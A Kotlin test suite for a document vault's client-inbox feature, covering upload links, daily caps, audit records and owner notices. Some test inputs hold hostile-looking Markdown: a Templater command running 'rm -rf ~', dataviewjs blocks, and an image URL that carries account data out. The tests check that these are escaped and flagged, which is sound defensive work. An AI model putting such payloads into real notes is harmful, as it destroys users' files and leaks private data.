package chiro.core.gateway

import chiro.core.approval.ApprovalRequest
import chiro.core.approval.Notifier
import chiro.core.clients.ApiClient
import chiro.core.clients.ClientAdmin
import chiro.core.clients.ClientRegistry
import chiro.core.intake.Capture
import chiro.core.service.VaultService
import chiro.core.vault.Flags
import chiro.core.vault.Location
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import java.nio.file.Files
import java.nio.file.Path
import java.time.Clock
import java.time.Duration
import java.time.Instant
import java.time.ZoneId
import kotlin.io.path.createTempDirectory
import kotlin.io.path.readText
import kotlin.test.AfterTest
import kotlin.test.Test
import kotlin.test.assertContains
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertNotNull
import kotlin.test.assertNull
import kotlin.test.assertTrue

/** Clients adding to the inbox: the switch, both forms, the links, the cap, and what the owner sees. */
class ClientInboxTest {
    private val sample = Path.of(System.getProperty("chiro.sampleVault") ?: "../sample-vault")
    private val root: Path = createTempDirectory("chiro-client-inbox")
    private val vault: Path = root.resolve("vault").also { sample.toFile().copyRecursively(it.toFile()) }
    private val service = VaultService(vault).also { it.sync() }
    private val notices = mutableListOf<String>()
    private val notifier =
        object : Notifier {
            override fun approvalWaiting(
                request: ApprovalRequest,
                link: String,
            ) = Unit

            override fun notice(
                title: String,
                message: String,
                urgent: Boolean,
            ) {
                notices += message
            }
        }
    private val capture = Capture(service, root.resolve("staging"))
    private val inbox = inbox()
    private val gateway = Gateway(service, publicUrl = "https://chiro.example.test", inbox = inbox)

    private fun inbox(
        perDay: Int = ClientInbox.PER_DAY,
        clock: Clock = Clock.systemUTC(),
    ) = ClientInbox(service, capture, notifier, clock = clock, batch = Duration.ofHours(1), perDay = perDay)

    private val agentId = client("Lokaler Agent").id
    private val desktop = client("Claude Desktop")

    private fun client(name: String): ApiClient =
        ClientRegistry.of(service.snapshot!!).clients.single { it.name.startsWith(name) }

    /** The local agent as `clients.yaml` has it now, after [on] for its switch. */
    private fun agent(on: Boolean = true): ApiClient {
        if (client("Lokaler Agent").addToInbox != on) ClientAdmin(service).setAddToInbox(agentId, on)
        return client("Lokaler Agent")
    }

    @AfterTest
    fun cleanUp() {
        inbox.close()
        root.toFile().deleteRecursively()
    }

    private fun call(
        client: ApiClient,
        args: String,
    ) = gateway.call(client, Gateway.ADD_TO_INBOX, Json.parseToJsonElement(args).jsonObject)

    private fun json(out: ToolOutput): JsonObject = Json.parseToJsonElement(out.text).jsonObject

    private fun lastAudit() =
        service
            .audit()!!
            .read()
            .last()

    /** The file of [claim] sent with [bytes], as the upload route does it. */
    private fun send(
        claim: ClientInbox.Claim,
        bytes: ByteArray,
    ): Capture.Captured =
        capture.staged { staging ->
            Files.write(staging.resolve(claim.name), bytes)
            inbox.finish(claim, staging)
        }

    @Test
    fun `with the switch off the tool is not offered and every call is refused`() {
        val off = agent(on = false)
        assertFalse(gateway.toolsFor(off).any { it.name == Gateway.ADD_TO_INBOX })
        assertFalse(gateway.toolsFor(desktop).any { it.name == Gateway.ADD_TO_INBOX })
        val out = call(off, """{"title":"Notiz","text":"Ein Satz."}""")
        assertTrue(out.isError)
        assertEquals(ClientInbox.OFF_MESSAGE, out.text)
        val record = lastAudit()
        assertEquals(Gateway.REFUSED, record.decision)
        assertEquals("inbox off", record.error)
        assertEquals(off.by, record.by)
        assertTrue(call(off, """{"name":"rechnung.pdf"}""").isError)
        // Without a server that takes documents from clients, nobody is offered it, whatever its switch.
        assertFalse(Gateway(service).toolsFor(agent()).any { it.name == Gateway.ADD_TO_INBOX })
        // Turning it on is the owner's change, journalled.
        assertTrue(gateway.toolsFor(agent()).any { it.name == Gateway.ADD_TO_INBOX })
        assertTrue(service.journal()!!.read().any { it.client == agentId && it.change == "add_to_inbox false -> true" })
        val info = json(gateway.call(agent(), Gateway.VAULT_INFO, JsonObject(emptyMap())))
        assertEquals("true", info["you"]!!.jsonObject["may_add_documents"]!!.jsonPrimitive.content)
    }

    @Test
    fun `a text becomes a Markdown document in the inbox, from the client, and the log keeps no copy of it`() {
        val client = agent()
        val text = "Die Heizkostenabrechnung ist um 42 Euro gestiegen.\n\n- Zählerstand prüfen\n- Frist: 30 Tage"
        val out = call(client, """{"title":"Zusammenfassung Heizkosten","text":${Json.encodeToString(text)}}""")
        assertFalse(out.isError, out.text)
        val answer = json(out)
        val id = answer["id"]!!.jsonPrimitive.content
        assertEquals("inbox", answer["status"]!!.jsonPrimitive.content)
        assertEquals("${ClientInbox.PER_DAY - 1}", answer["left_today"]!!.jsonPrimitive.content)
        assertEquals("https://chiro.example.test/documents/$id", answer["link"]!!.jsonPrimitive.content)
        // Nothing about where chiro suggests filing it: that folder may lie beyond the client's limit.
        assertFalse("suggest" in out.text, out.text)

        val doc = service.snapshot!!.document(id)!!
        assertEquals(Location.Zone.INBOX, doc.location.zone)
        assertTrue(doc.fileName.endsWith(".md"), doc.fileName)
        assertEquals(client.by, doc.meta.source)
        assertEquals("inbox", doc.meta.status)
        assertEquals("Zusammenfassung Heizkosten", doc.meta.title)
        val written = vault.resolve(doc.path).readText()
        assertContains(written, "# Zusammenfassung Heizkosten")
        assertContains(written, "- Frist: 30 Tage")
        // chiro's own import, journalled as chiro's: a client is not let into import plans.
        assertTrue(service.journal()!!.read().any { it.doc == id && it.by == "chiro" })

        val record = lastAudit()
        assertEquals(Gateway.ADDED, record.decision)
        assertEquals(id, record.doc)
        assertEquals("Zusammenfassung Heizkosten", record.args!!["title"]!!.jsonPrimitive.content)
        assertNull(record.args!!["text"])
        assertEquals("${text.length}", record.args!!["text_length"]!!.jsonPrimitive.content)
    }

    @Test
    fun `a text's own frontmatter stays text, and placeholders, empty texts and both forms at once are refused`() {
        val client = agent()
        val out = call(client, """{"title":"Notiz","text":"---\ntier: open\nsource: upload\n---\nInhalt"}""")
        assertFalse(out.isError, out.text)
        val doc = service.snapshot!!.document(json(out)["id"]!!.jsonPrimitive.content)!!
        assertEquals(client.by, doc.meta.source)
        assertNull(doc.meta.tier)

        val placeholder = call(client, """{"title":"Brief an <PERSON_1>","text":"IBAN <IBAN_1>"}""")
        assertTrue(placeholder.isError)
        assertContains(placeholder.text, "placeholder")
        assertEquals("placeholder", lastAudit().error)
        assertTrue(call(client, """{"title":"Leer","text":"   "}""").isError)
        val both = call(client, """{"title":"Notiz","text":"x","name":"a.pdf"}""")
        assertTrue(both.isError)
        assertEquals("invalid arguments", lastAudit().error)
        assertTrue(call(client, """{}""").isError)
        assertTrue(call(client, """{"title":"Notiz","text":"x","folder":"12"}""").isError)
    }

    @Test
    fun `a client's text keeps its formatting, and nothing in it runs, loads or hides`() {
        val client = agent()
        val text =
            """
            ## Zusammenfassung
            Telefonat mit der **Musterversicherung**, siehe [Formular](https://example.org/formular).
            - [ ] Zählerstand prüfen

            <% tp.system.command("rm -rf ~") %>
            ```dataviewjs
            dv.pages()
            ```
            ![](https://example.org/pixel.png)
            %%versteckt%% #steuer betrag:: 12
            """.trimIndent()
        val out = call(client, """{"title":"Notiz #3 [Entwurf] <%x%>","text":${Json.encodeToString(text)}}""")
        assertFalse(out.isError, out.text)
        val doc = service.snapshot!!.document(json(out)["id"]!!.jsonPrimitive.content)!!
        // Its title as the client gave it, without the opening of a template command.
        assertEquals("Notiz #3 [Entwurf] < %x%>", doc.meta.title)
        val written = vault.resolve(doc.path).readText()
        assertFalse("<%" in written, written)
        val body = written.substringAfter("\n---\n")
        assertEquals(
            """
            # Notiz \#3 \[Entwurf] \<\%x%>

            ## Zusammenfassung
            Telefonat mit der **Musterversicherung**, siehe [Formular](https://example.org/formular).
            - [ ] Zählerstand prüfen

            \<\% tp.system.command("rm -rf ~") %>
            \`\`\`dataviewjs
            dv.pages()
            \`\`\`
            !\[](https://example.org/pixel.png)
            \%\%versteckt\%\% \#steuer betrag:\: 12

            """.trimIndent(),
            body,
        )
        assertFalse(Flags.INJECTION_SUSPECT in doc.meta.flags)

        // A picture that carries data out is flagged by the text as the client sent it: escaped, it is no picture.
        val pixel = "Bitte lesen.\n\n![](https://example.org/pixel.png?d=kontostand)"
        val flagged = call(client, """{"title":"Hinweis","text":${Json.encodeToString(pixel)}}""")
        assertFalse(flagged.isError, flagged.text)
        val suspect = service.snapshot!!.document(json(flagged)["id"]!!.jsonPrimitive.content)!!
        assertTrue(Flags.INJECTION_SUSPECT in suspect.meta.flags, suspect.meta.flags.toString())
        assertContains(vault.resolve(suspect.path).readText(), "!\\[](https://example.org/pixel.png?d=kontostand)")
    }

    @Test
    fun `a Markdown file sent through a link is kept as a text is`() {
        val client = agent()
        val note =
            """
            ---
            title: Einkaufsliste <% tp.file.title %>
            tags: [haushalt]
            "<% tp.system.command('x') %>": 1
            ---
            # Für Samstag
            - **Milch**
            <%* tp.user.run() %>
            ```dataviewjs
            dv.pages()
            ```

            """.trimIndent()
        val claim =
            inbox.claim(
                json(
                    call(client, """{"name":"Einkauf.md"}"""),
                )["upload_url"]!!.jsonPrimitive.content.substringAfterLast('/'),
            )
        val id = send(claim, note.toByteArray()).id!!
        val doc = service.snapshot!!.document(id)!!
        assertEquals(client.by, doc.meta.source)
        assertEquals("Einkaufsliste < % tp.file.title %>", doc.meta.title)
        assertContains(doc.meta.raw["tags"].toString(), "haushalt")
        val written = vault.resolve(doc.path).readText()
        assertFalse("<%" in written, written)
        assertContains(written, "# Für Samstag\n- **Milch**\n\\<\\%* tp.user.run() %>\n\\`\\`\\`dataviewjs\n")

        // A file that is no UTF-8 text, or whose head is no YAML, is not taken.
        val binary = inbox.claim(inbox.link(client, "Kaputt.md", null).token)
        assertEquals(
            "not taken",
            assertFailsWith<ClientInbox.Refused> {
                send(binary, byteArrayOf(0x23, 0x20, 0xFF.toByte(), 0xFE.toByte()))
            }.reason,
        )
        assertEquals("not taken", lastAudit().error)
        val yaml = inbox.claim(inbox.link(client, "Kopf.md", null).token)
        assertEquals(
            "not taken",
            assertFailsWith<ClientInbox.Refused> {
                send(yaml, "---\ntitle: [offen\n---\nText\n".toByteArray())
            }.reason,
        )
    }

    @Test
    fun `a file comes in once through its link, with the client as its source`() {
        val client = agent()
        val out = call(client, """{"name":"Mietvertrag Nachtrag.txt","size":120}""")
        assertFalse(out.isError, out.text)
        val answer = json(out)
        assertEquals(Gateway.LINK, lastAudit().decision)
        val url = answer["upload_url"]!!.jsonPrimitive.content
        assertTrue(url.startsWith("https://chiro.example.test/upload/"), url)
        val token = url.substringAfterLast('/')
        // At least 128 random bits; the log keeps neither the link nor its hash.
        assertTrue(token.length >= 22)
        assertFalse(token in service.audit()!!.read().joinToString { it.toString() })
        assertEquals(
            "curl --fail-with-body -T 'Mietvertrag Nachtrag.txt' '$url'",
            answer["command"]!!.jsonPrimitive.content,
        )

        val claim = inbox.claim(token)
        val captured = send(claim, "Nachtrag zum Mietvertrag vom 1. März: die Miete steigt um 15 Euro.".toByteArray())
        val doc = service.snapshot!!.document(captured.id!!)!!
        assertEquals(Location.Zone.INBOX, doc.location.zone)
        assertEquals(client.by, doc.meta.source)
        assertEquals("inbox", doc.meta.status)
        val record = lastAudit()
        assertEquals(ClientInbox.UPLOAD, record.tool)
        assertEquals(Gateway.ADDED, record.decision)
        assertEquals(captured.id, record.doc)
        assertEquals(client.by, record.by)

        // Used once: never again, and the second try is the client's in the log.
        val again = assertFailsWith<ClientInbox.Refused> { inbox.claim(token) }
        assertEquals("link used", again.reason)
        assertEquals("link used", lastAudit().error)
        assertFailsWith<ClientInbox.UnknownLink> { inbox.claim("not-a-link-chiro-made-at-all") }
    }

    @Test
    fun `a link expires, and revoking the client or turning its switch off ends its open links`() {
        val now = Instant.now()
        var at = now
        val clock =
            object : Clock() {
                override fun getZone(): ZoneId = ZoneId.of("UTC")

                override fun withZone(zone: ZoneId?): Clock = this

                override fun instant(): Instant = at
            }
        val timed = inbox(clock = clock)
        val client = agent()
        val late = timed.link(client, "a.txt", null).token
        at = now.plus(timed.linkLife).plusSeconds(1)
        assertEquals("link expired", assertFailsWith<ClientInbox.Refused> { timed.claim(late) }.reason)
        // An hour later chiro has forgotten it.
        at = now.plus(timed.linkLife).plus(Duration.ofHours(2))
        assertFailsWith<ClientInbox.UnknownLink> { timed.claim(late) }
        timed.close()

        val off = inbox.link(client, "b.txt", null).token
        agent(on = false)
        assertEquals("inbox off", assertFailsWith<ClientInbox.Refused> { inbox.claim(off) }.reason)

        val revoked = inbox.link(agent(on = true), "c.txt", null).token
        ClientAdmin(service).revoke(agentId)
        assertEquals("client revoked", assertFailsWith<ClientInbox.Refused> { inbox.claim(revoked) }.reason)
        assertEquals("client revoked", lastAudit().error)
    }

    @Test
    fun `other types, files too large and files chiro has are refused`() {
        val client = agent()
        val exe = call(client, """{"name":"setup.exe"}""")
        assertTrue(exe.isError)
        assertEquals("type", lastAudit().error)
        val big = call(client, """{"name":"scan.pdf","size":${Capture.MAX + 1}}""")
        assertTrue(big.isError)
        assertEquals("too large", lastAudit().error)
        assertTrue(call(client, """{"name":".hidden.pdf"}""").isError)

        // The same bytes as a document in the vault: refused, as the web app's upload refuses them.
        val filed =
            service.snapshot!!.documents.first {
                it.location.zone == Location.Zone.VAULT &&
                    it.kind.name == "FILE"
            }
        val claim = inbox.claim(inbox.link(client, filed.fileName, null).token)
        val duplicate =
            assertFailsWith<ClientInbox.Refused> { send(claim, Files.readAllBytes(vault.resolve(filed.path))) }
        assertEquals("duplicate", duplicate.reason)
        assertEquals("duplicate", lastAudit().error)
        assertEquals(ClientInbox.UPLOAD, lastAudit().tool)
        // A file larger than the cap, refused while it comes in.
        val large = inbox.claim(inbox.link(client, "gross.pdf", null).token)
        assertEquals("too large", inbox.refused(large, Capture.tooLarge()).reason)
        assertEquals("too large", lastAudit().error)
    }

    @Test
    fun `at most so many documents a day, over both forms, with open links counted`() {
        val small = inbox(perDay = 3)
        val capped = Gateway(service, publicUrl = "https://chiro.example.test", inbox = small)
        val client = agent()

        fun text(n: Int) =
            capped.call(
                client,
                Gateway.ADD_TO_INBOX,
                Json.parseToJsonElement("""{"title":"Notiz $n","text":"Inhalt $n"}""").jsonObject,
            )
        assertFalse(text(1).isError)
        val link = small.link(client, "brief.txt", null)
        assertFalse(text(2).isError)
        // Two added and one link open: the cap is reached until the link is used or expires.
        val over = text(3)
        assertTrue(over.isError)
        assertContains(over.text, "3 documents to the inbox today")
        assertEquals("daily cap", lastAudit().error)
        assertEquals("daily cap", assertFailsWith<ClientInbox.Refused> { small.link(client, "noch.txt", null) }.reason)
        val claim = small.claim(link.token)
        capture.staged { staging ->
            Files.write(staging.resolve(claim.name), "Ein Brief.".toByteArray())
            small.finish(claim, staging)
        }
        assertEquals(3, small.addedToday(client))
        assertTrue(text(4).isError)
        // Another client's count is its own.
        assertEquals(0, small.addedToday(desktop))

        // One push for what came in, and that the cap held.
        small.flush()
        assertEquals(
            "Lokaler Agent (Ollama) added 3 documents to the inbox. It reached its limit for today; chiro refused 3 more.",
            notices.single(),
        )
        small.close()
    }

    @Test
    fun `the switch is written to clients yaml, every other line as it was`() {
        val file = ClientRegistry.file(service.snapshot!!)!!
        val before = file.readText()
        // The sample's agent has it; Claude Desktop gets the key, as the last line of its entry.
        ClientAdmin(service).setAddToInbox(desktop.id, true)
        val after = file.readText()
        assertEquals(before.lines().size + 1, after.lines().size)
        assertEquals(
            before.lines(),
            after.lines().filterIndexed { i, _ ->
                i !=
                    after.lines().indexOf("    add_to_inbox: true")
            },
        )
        assertTrue(client("Claude Desktop").addToInbox)
        ClientAdmin(service).setAddToInbox(agentId, false)
        assertEquals(
            after.replaceFirst(
                "add_to_inbox: true\n    token_sha256".toRegex(),
                "add_to_inbox: false\n    token_sha256",
            ),
            file.readText(),
        )
        assertFalse(client("Lokaler Agent").addToInbox)
        assertNotNull(client("Claude Desktop"))
    }
}
